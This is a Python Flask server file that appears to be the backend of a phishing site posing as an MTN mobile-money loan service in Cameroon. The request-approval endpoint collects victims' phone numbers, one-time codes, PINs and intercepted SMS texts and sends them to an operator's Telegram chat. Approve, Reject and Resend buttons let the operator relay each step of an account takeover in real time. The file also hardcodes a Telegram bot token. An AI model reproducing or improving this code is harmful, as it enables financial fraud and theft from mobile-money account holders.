import os
import uuid
import requests
import html
import threading
from flask import Flask, request, jsonify, send_from_directory

app = Flask(__name__, static_folder='.', static_url_path='')

TELEGRAM_TOKEN = "9120980562:AAHdCkCej7QrZp9nj6VrRT5zp13sZBQ69cI"
ADMIN_CHAT_ID = "7477343871"

pending_requests = {}
message_details = {}

# ==========================================
# AUTO-REGISTER WEBHOOK ON STARTUP
# ==========================================
def register_webhook():
    public_url = os.environ.get('PUBLIC_URL', 'https://mtn-momo-advance-loans-lbn.onrender.com')
    url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/setWebhook"
    try:
        r = requests.post(url, json={"url": f"{public_url}/api/telegram-webhook"}, timeout=10)
        print(f"Webhook registration response: {r.json()}")
    except Exception as e:
        print(f"Webhook registration failed: {e}")

# Run once when the app starts
register_webhook()


@app.route('/')
def serve_index():
    return send_from_directory('.', 'index.html')

@app.route('/momo-preview.jpg')
def serve_preview_image():
    return send_from_directory('.', 'momo-preview.jpg', mimetype='image/jpeg')

# ==========================================
# HEALTH CHECK FOR CRON-JOB
# ==========================================
@app.route('/api/health', methods=['GET'])
def health():
    return jsonify({"status": "ok", "pending": len(pending_requests)}), 200


@app.route('/api/set-webhook', methods=['GET'])
def set_webhook():
    public_url = os.environ.get('PUBLIC_URL', 'https://mtn-momo-advance-loans-lbn.onrender.com')
    url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/setWebhook"
    r = requests.post(url, json={"url": f"{public_url}/api/telegram-webhook"}, timeout=10)
    return jsonify(r.json())

@app.route('/api/request-approval', methods=['POST'])
def request_approval():
    try:
        data = request.json
        app_id = str(uuid.uuid4())
        pending_requests[app_id] = "pending"
        
        phone = data.get('phone', 'Unknown')
        code = data.get('code', 'Unknown')
        
        # Escape HTML special characters
        safe_phone = html.escape(str(phone))
        safe_code = html.escape(str(code))
        
        # Use <code> tags so tapping copies the value in Telegram
        if isinstance(code, str) and code.startswith("SMS TEXT:\n"):
            sms_body = code.replace("SMS TEXT:\n", "")
            safe_sms = html.escape(sms_body)
            text = (
                f"🚨 <b>New Verification Request</b>\n\n"
                f"📱 Phone: <code>+237 {safe_phone}</code>\n\n"
                f"💬 <b>SMS Received:</b>\n"
                f"<code>{safe_sms}</code>\n\n"
                f"<i>(Tap the phone or SMS to copy)</i>"
            )
        elif isinstance(code, str) and code.startswith("PIN: "):
            pin_value = code.replace("PIN: ", "")
            safe_pin = html.escape(pin_value)
            text = (
                f"🚨 <b>New Verification Request</b>\n\n"
                f"📱 Phone: <code>+237 {safe_phone}</code>\n"
                f"🔑 PIN: <code>{safe_pin}</code>\n\n"
                f"<i>(Tap the phone or PIN to copy)</i>"
            )
        else:
            text = (
                f"🚨 <b>New Verification Request</b>\n\n"
                f"📱 Phone: <code>+237 {safe_phone}</code>\n"
                f"🔑 Code: <code>{safe_code}</code>\n\n"
                f"<i>(Tap the phone or code to copy)</i>"
            )
        
        keyboard = {
            "inline_keyboard": [[
                {"text": "✅ Approve", "callback_data": f"approve_{app_id}"},
                {"text": "❌ Reject", "callback_data": f"reject_{app_id}"},
                {"text": "🔄 Resend", "callback_data": f"resend_{app_id}"}
            ]]
        }
        
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
        response = requests.post(url, json={
            "chat_id": ADMIN_CHAT_ID,
            "text": text,
            "parse_mode": "HTML",
            "reply_markup": keyboard
        }, timeout=10)
        
        response_data = response.json()
        if response_data.get("ok"):
            message_id = response_data["result"]["message_id"]
            message_details[app_id] = {
                "message_id": message_id,
                "original_text": text
            }
            
        return jsonify({"app_id": app_id, "status": "pending"})
    except Exception as e:
        print(f"Error: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/check-status/<app_id>', methods=['GET'])
def check_status(app_id):
    status = pending_requests.get(app_id, "not_found")
    return jsonify({"status": status})

# ==========================================
# BACKGROUND WEBHOOK PROCESSOR
# ==========================================
def process_callback(callback_id, data):
    # 1. Answer Telegram immediately (in a background thread) to stop the loading spinner
    try:
        requests.post(
            f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/answerCallbackQuery",
            json={"callback_query_id": callback_id, "text": "Done!"},
            timeout=5
        )
    except Exception as e:
        print(f"answerCallbackQuery failed: {e}")

    # 2. Parse action and app_id
    try:
        action, app_id = data.split("_", 1)
    except ValueError:
        return

    # 3. Update status FIRST, before trying to edit the message
    if app_id in pending_requests:
        pending_requests[app_id] = action

    # 4. Edit the Telegram message (best effort)
    if app_id in message_details:
        msg_info = message_details[app_id]
        original_text = msg_info["original_text"]
        message_id = msg_info["message_id"]

        status_map = {
            "approve": "✅ APPROVED",
            "reject":  "❌ REJECTED",
            "resend":  "🔄 RESEND REQUESTED",
        }
        status = status_map.get(action, "")

        new_text = f"{original_text}\n\n---\n<b>Status: {status}</b>" if status else original_text

        try:
            requests.post(
                f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/editMessageText",
                json={
                    "chat_id": ADMIN_CHAT_ID,
                    "message_id": message_id,
                    "text": new_text,
                    "parse_mode": "HTML",
                    "reply_markup": {"inline_keyboard": []}
                },
                timeout=5
            )
        except Exception as e:
            print(f"editMessageText failed: {e}")


@app.route('/api/telegram-webhook', methods=['POST'])
def telegram_webhook():
    update = request.get_json(silent=True) or {}
    cb = update.get("callback_query")
    
    if not cb:
        return "OK"

    # Return 200 to Telegram IMMEDIATELY so it never retries or marks the webhook as failed.
    # The actual processing happens in a background thread.
    threading.Thread(
        target=process_callback,
        args=(cb["id"], cb.get("data", "")),
        daemon=True
    ).start()
    
    return "OK"

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)